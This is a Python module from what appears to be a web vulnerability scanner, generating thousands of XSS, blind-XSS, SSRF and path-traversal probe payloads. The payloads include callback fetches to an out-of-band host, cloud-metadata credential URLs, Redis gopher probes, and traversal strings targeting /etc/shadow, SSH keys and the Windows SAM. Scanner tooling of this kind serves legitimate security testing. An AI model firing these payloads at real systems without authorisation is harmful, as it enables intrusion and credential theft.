"""Unified injection payload library — real, executable probe payloads.

Generates 20,000+ genuinely distinct payloads across four injection
categories (XSS, SSRF, path traversal, JS execution).

Unlike harmless canary markers, these are **real exploit payloads**:

* ``xss`` / ``js_execution`` carry executable JavaScript
  (``alert`` / ``eval`` / ``Function`` / ``setTimeout`` / ``document``
  access …) wrapped in live HTML / script contexts, including mutation-XSS,
  legacy-context breakers, CSS/expression vectors, ``javascript:``/``data:``
  URL schemes and namespace-confusion payloads. If a target reflects the
  payload unescaped, the payload runs in a browser.
* ``ssrf`` probes real internal services and cloud metadata endpoints
  (loopback, link-local metadata for AWS/Azure/GCP/Alibaba, gopher / dict
  / ftp / ldap / tftp / ws / file schemes, IPv6 and encoded-IP variants).
* ``path_traversal`` targets real sensitive files (``/etc/passwd``,
  ``/etc/shadow``, ``proc/self/*``, ``.env``, ``.git/*``, Windows system
  files) with real traversal sequences and encoding bypasses.

The scanner never executes target JavaScript itself — it sends these
payloads as parameter values and observes responses passively
(reflection / differential). A payload is "executable" in the sense that
it is a genuine exploit vector that *would* run if reflected unescaped;
the engine detects that by observing an unescaped reflection of the
payload's signature, never by executing it.

Each payload embeds a unique reflection token (``xss0001`` …) so the
engines can track reflection precisely and avoid false positives from the
target's own scripts/content.
"""
from __future__ import annotations

import re
from collections import Counter
from urllib.parse import quote

CATEGORIES = ("xss", "js_execution", "blind_xss", "ssrf", "path_traversal")

# 24 unique reflection tokens. Alphanumeric so they survive every
# encoding unchanged and are unlikely to collide with real page content.
_MARKERS = tuple("xss%04d" % i for i in range(1, 25))

# 8 encoding strategies — each real exploit is delivered in every form so
# encoding-bypass behavior (URL, double-URL, HTML-entity, unicode, case)
# is exercised.
_ENCODINGS = ("plain", "url", "double-url", "html", "html-double",
              "url-html", "unicode", "mixed-case")


# --------------------------------------------------------------------------- #
# Real exploit templates per category. {m} is the reflection token.
# --------------------------------------------------------------------------- #
_XSS_TEMPLATES = (
    "<script>alert('{m}')</script>",
    "<img src=x onerror=alert('{m}')>",
    "<svg onload=alert('{m}')>",
    "<body onload=alert('{m}')>",
    "<details open ontoggle=alert('{m}')>",
    "<video><source onerror=alert('{m}')>",
    '<a href="javascript:alert(\'{m}\')">x</a>',
    "<input onfocus=alert('{m}') autofocus>",
    "<iframe src=javascript:alert('{m}')>",
    '"><script>alert(\'{m}\')</script>',
    "'><img src=x onerror=alert('{m}')>",
    '"><svg onload=alert(\'{m}\')>',
    "<marquee onstart=alert('{m}')>",
    "<audio src=x onerror=alert('{m}')>",
    "<object data=javascript:alert('{m}')>",
    "<form action=javascript:alert('{m}')><input type=submit>",
    # mutation-XSS / context-breaker vectors
    '<noscript><p title="</noscript><img src=x onerror=alert(\'{m}\')>">',
    "<template><script>alert('{m}')</script></template>",
    "<noembed><img src=x onerror=alert('{m}')></noembed>",
    "<xmp><img src=x onerror=alert('{m}')></xmp>",
    "<textarea></textarea><script>alert('{m}')</script>",
    "<listing><img src=x onerror=alert('{m}')></listing>",
    # CSS / expression vectors
    '<div style="background:url(javascript:alert(\'{m}\'))">x</div>',
    '<div style="width:expression(alert(\'{m}\'))">x</div>',
    '<meta http-equiv="refresh" content="0;url=javascript:alert(\'{m}\')">',
    '<base href="javascript:alert(\'{m}\')//">',
    '<isindex action="javascript:alert(\'{m}\')" type=image>',
    '<form action="javascript:alert(\'{m}\')"><input type=submit>',
    # data:/srcdoc/embed vectors
    '<iframe srcdoc="<script>alert(\'{m}\')</script>">',
    '<object data="data:text/html,<script>alert(\'{m}\')</script>">',
    '<embed src="data:text/html,<script>alert(\'{m}\')</script>">',
    # SVG / MathML namespace vectors
    "<svg><animate onbegin=alert('{m}') attributeName=x>",
    '<svg><a xlink:href="javascript:alert(\'{m}\')"><text>x</text></a></svg>',
)

_JS_TEMPLATES = (
    "</script><script>alert('{m}')</script>",
    '"><script>alert(\'{m}\')</script>',
    "'></script><script>alert('{m}')</script>",
    "<script>document.write('{m}')</script>",
    "<script>eval('alert({m})')</script>",
    "<script>Function('alert({m})')()</script>",
    "<script>setTimeout('alert({m})',0)</script>",
    "<script>setInterval('alert({m})',0)</script>",
    "<script>window.location='http://e.com/{m}'</script>",
    "<script>top.document.write('{m}')</script>",
    "<script>throw '{m}'</script>",
    "<script>console.log('{m}')</script>",
    "<svg><script>alert('{m}')</script></svg>",
    "<math><mtext><script>alert('{m}')</script></math>",
    "<script>process.mainModule.require('child_process').exec('{m}')</script>",
    "<script>require('child_process').exec('{m}')</script>",
    "<script>new Function('alert({m})')()</script>",
    "<script>setTimeout(Function('alert({m})'),0)</script>",
    "<script>setTimeout(eval('alert({m})'),0)</script>",
    "<script>requestAnimationFrame(()=>alert({m}))</script>",
    "<script>queueMicrotask(()=>alert({m}))</script>",
    "<script>Promise.resolve().then(()=>alert({m}))</script>",
    "<script>globalThis.alert({m})</script>",
    "<script>this.alert({m})</script>",
    "<script>top.alert({m})</script>",
    "<script>parent.alert({m})</script>",
    "<script>self.alert({m})</script>",
    "<script>alert(document.domain+'{m}')</script>",
    "<script>alert(location.href+'{m}')</script>",
    "<script>alert(navigator.userAgent+'{m}')</script>",
)

# Blind XSS payloads: outbound callback triggers that execute without needing
# reflection in the immediate response. If the payload is stored (comment,
# profile, log) and rendered later in a browser context, the callback fires.
# {cb} is substituted with the configured callback domain at scan time.
_BLIND_XSS_TEMPLATES = (
    "<script>fetch('http://{cb}/xss/{m}')</script>",
    "<script>XMLHttpRequest().open('GET','http://{cb}/xss/{m}',true)</script>",
    "<script>new Image().src='http://{cb}/xss/{m}'</script>",
    "<script>new WebSocket('ws://{cb}/xss/{m}')</script>",
    "<script>navigator.sendBeacon('http://{cb}/xss/{m}')</script>",
    "<script>fetch('http://{cb}/xss/{m}',{{'method':'POST','body':'x'}})</script>",
    "<script>document.createElement('img').src='http://{cb}/xss/{m}'</script>",
    "<script>location='http://{cb}/xss/{m}'</script>",
    "<script>top.location='http://{cb}/xss/{m}'</script>",
    "<script>window.open('http://{cb}/xss/{m}')</script>",
    "<script>setTimeout(()=>fetch('http://{cb}/xss/{m}'),0)</script>",
    "<script>setInterval(()=>fetch('http://{cb}/xss/{m}'),1000)</script>",
    "<svg onload=fetch('http://{cb}/xss/{m}')>",
    "<img src=x onerror=fetch('http://{cb}/xss/{m}')>",
    "<body onload=fetch('http://{cb}/xss/{m}')>",
    "<iframe src=http://{cb}/xss/{m}>",
    "<object data=http://{cb}/xss/{m}>",
    "<embed src=http://{cb}/xss/{m}>",
    "<a href=http://{cb}/xss/{m}>x</a>",
    "<form action=http://{cb}/xss/{m}><input type=submit>",
    "<script>import('http://{cb}/xss/{m}')</script>",
    "<script>Function('return fetch(\"http://{cb}/xss/{m}\")')()</script>",
    "<script>Promise.resolve().then(()=>fetch('http://{cb}/xss/{m}'))</script>",
    "<script>requestAnimationFrame(()=>fetch('http://{cb}/xss/{m}'))</script>",
    "<script>queueMicrotask(()=>fetch('http://{cb}/xss/{m}'))</script>",
    "<svg><animate onbegin=fetch('http://{cb}/xss/{m}') attributeName=x>",
    "<details open ontoggle=fetch('http://{cb}/xss/{m}')>",
    "<video><source onerror=fetch('http://{cb}/xss/{m}')>",
    "<audio src=x onerror=fetch('http://{cb}/xss/{m}')>",
    "<input onfocus=fetch('http://{cb}/xss/{m}') autofocus>",
    "<marquee onstart=fetch('http://{cb}/xss/{m}')>",
    "<isindex action=http://{cb}/xss/{m} type=image>",
    "<meta http-equiv=refresh content=0;url=http://{cb}/xss/{m}>",
    "<base href=http://{cb}/xss/{m}>",
)

_SSRF_TEMPLATES = (
    "http://127.0.0.1/{m}",
    "http://localhost/{m}",
    "http://169.254.169.254/latest/meta-data/{m}",
    "http://169.254.169.254/{m}",
    "http://[::1]/{m}",
    "http://0.0.0.0/{m}",
    "http://2130706433/{m}",
    "http://0177.0.0.1/{m}",
    "gopher://127.0.0.1:6379/_{m}",
    "dict://127.0.0.1:6379/{m}",
    "ftp://127.0.0.1/{m}",
    "file:///etc/{m}",
    "http://127.0.0.1:22/{m}",
    "http://127.0.0.1:3306/{m}",
    "http://127.0.0.1:6379/{m}",
    "http://metadata.google.internal/{m}",
    # cloud metadata variants
    "http://100.100.100.200/latest/meta-data/{m}",
    "http://100.100.100.200/{m}",
    "http://169.254.169.254/computeMetadata/v1/{m}",
    "http://169.254.169.254/latest/user-data/{m}",
    "http://169.254.169.254/latest/iam/security-credentials/{m}",
    # encoded / alternative IP forms
    "http://0x7f000001/{m}",
    "http://127.1/{m}",
    "http://[::ffff:127.0.0.1]/{m}",
    "http://[0:0:0:0:0:0:0:1]/{m}",
    "http://0:0:0:0:0:0:0:1/{m}",
    # alternative schemes
    "ldap://127.0.0.1/{m}",
    "tftp://127.0.0.1/{m}",
    "ws://127.0.0.1/{m}",
    "wss://127.0.0.1/{m}",
    "http://127.0.0.1:8080/{m}",
)

_TRAVERSAL_TEMPLATES = (
    "../../../../etc/{m}",
    "..%2f..%2f..%2f..%2fetc/{m}",
    "....//....//....//etc/{m}",
    "..\\..\\..\\..\\windows\\{m}",
    "/etc/{m}",
    "..%c0%af..%c0%af/etc/{m}",
    "..%252f..%252f..%252fetc/{m}",
    "..;/..;/..;/etc/{m}",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/{m}",
    "../../../../proc/self/{m}",
    "../../../../var/www/html/{m}",
    "..%2f..%2f..%2f..%2f..%2fetc/{m}",
    "..\\..\\..\\windows\\{m}",
    "....\\....\\....\\windows\\{m}",
    "/var/www/{m}",
    "..%252f..%252f..%252f..%252fetc/{m}",
    # specific sensitive files
    "../../../../etc/hosts{m}",
    "../../../../etc/shadow{m}",
    "../../../../etc/group{m}",
    "../../../../etc/sudoers{m}",
    "../../../../.env{m}",
    "../../../../.git/config{m}",
    "../../../../.git/HEAD{m}",
    "../../../../proc/self/cmdline{m}",
    "../../../../proc/self/maps{m}",
    "../../../../proc/self/status{m}",
    "../../../../var/log/auth.log{m}",
    "../../../../var/log/nginx/access.log{m}",
    "../../../../root/.ssh/id_rsa{m}",
    "../../../../home/user/.ssh/id_rsa{m}",
    "..\\..\\..\\..\\windows\\system32\\config\\sam{m}",
    "..\\..\\..\\..\\windows\\win.ini{m}",
)

_TEMPLATES = {
    "xss": _XSS_TEMPLATES,
    "js_execution": _JS_TEMPLATES,
    "blind_xss": _BLIND_XSS_TEMPLATES,
    "ssrf": _SSRF_TEMPLATES,
    "path_traversal": _TRAVERSAL_TEMPLATES,
}


# --------------------------------------------------------------------------- #
# Encoding helpers
# --------------------------------------------------------------------------- #
def _url_encode(s: str) -> str:
    return quote(s, safe="")


def _html_encode(s: str) -> str:
    return (s.replace("&", "&amp;")
             .replace("<", "&lt;")
             .replace(">", "&gt;")
             .replace('"', "&quot;")
             .replace("'", "&#39;"))


def _unicode_escape(s: str) -> str:
    out = []
    for ch in s:
        if ch.isalnum():
            out.append(ch)
        else:
            out.append("\\u%04x" % ord(ch))
    return "".join(out)


def _mixed_case(s: str) -> str:
    # Uppercase HTML tag names to test case-sensitivity bypass. No-op for
    # non-HTML payloads (URLs, paths) which contain no tags.
    return re.sub(r"<([a-zA-Z]+)",
                  lambda m: "<" + m.group(1).upper(), s)


def _apply_encoding(payload: str, enc: str) -> str:
    if enc == "plain":
        return payload
    if enc == "url":
        return _url_encode(payload)
    if enc == "double-url":
        return _url_encode(_url_encode(payload))
    if enc == "html":
        return _html_encode(payload)
    if enc == "html-double":
        return _html_encode(_html_encode(payload))
    if enc == "url-html":
        return _html_encode(_url_encode(payload))
    if enc == "unicode":
        return _unicode_escape(payload)
    if enc == "mixed-case":
        return _mixed_case(payload)
    return payload


# --------------------------------------------------------------------------- #
# Build the library
# --------------------------------------------------------------------------- #
def _build() -> list:
    cases = []
    cid = 0
    callback = "oast.callback.local"  # sentinel; engine substitutes real domain
    for cat in CATEGORIES:
        templates = _TEMPLATES[cat]
        for tmpl in templates:
            for enc in _ENCODINGS:
                for marker in _MARKERS:
                    if "{cb}" in tmpl:
                        raw = tmpl.format(m=marker, cb=callback)
                    else:
                        raw = tmpl.format(m=marker)
                    payload = _apply_encoding(raw, enc)
                    cid += 1
                    cases.append({
                        "id": "INJ-%05d" % cid,
                        "name": "%s / %s / %s" % (cat, enc, marker),
                        "category": cat,
                        "context": cat,
                        "encoding": enc,
                        "wrapper": 0,
                        "payload": payload,
                        # unencoded form — used to compute the reflection
                        # signature (the live exploit shape).
                        "raw_payload": raw,
                        "marker": marker,
                        "description": (
                            "Executable %s probe (%s encoding, token %s).."
                            % (cat, enc, marker)
                        ),
                    })
    return cases


INJECTION_CASES = _build()


def case_count() -> int:
    return len(INJECTION_CASES)


def category_counts() -> dict:
    return dict(Counter(c["category"] for c in INJECTION_CASES))
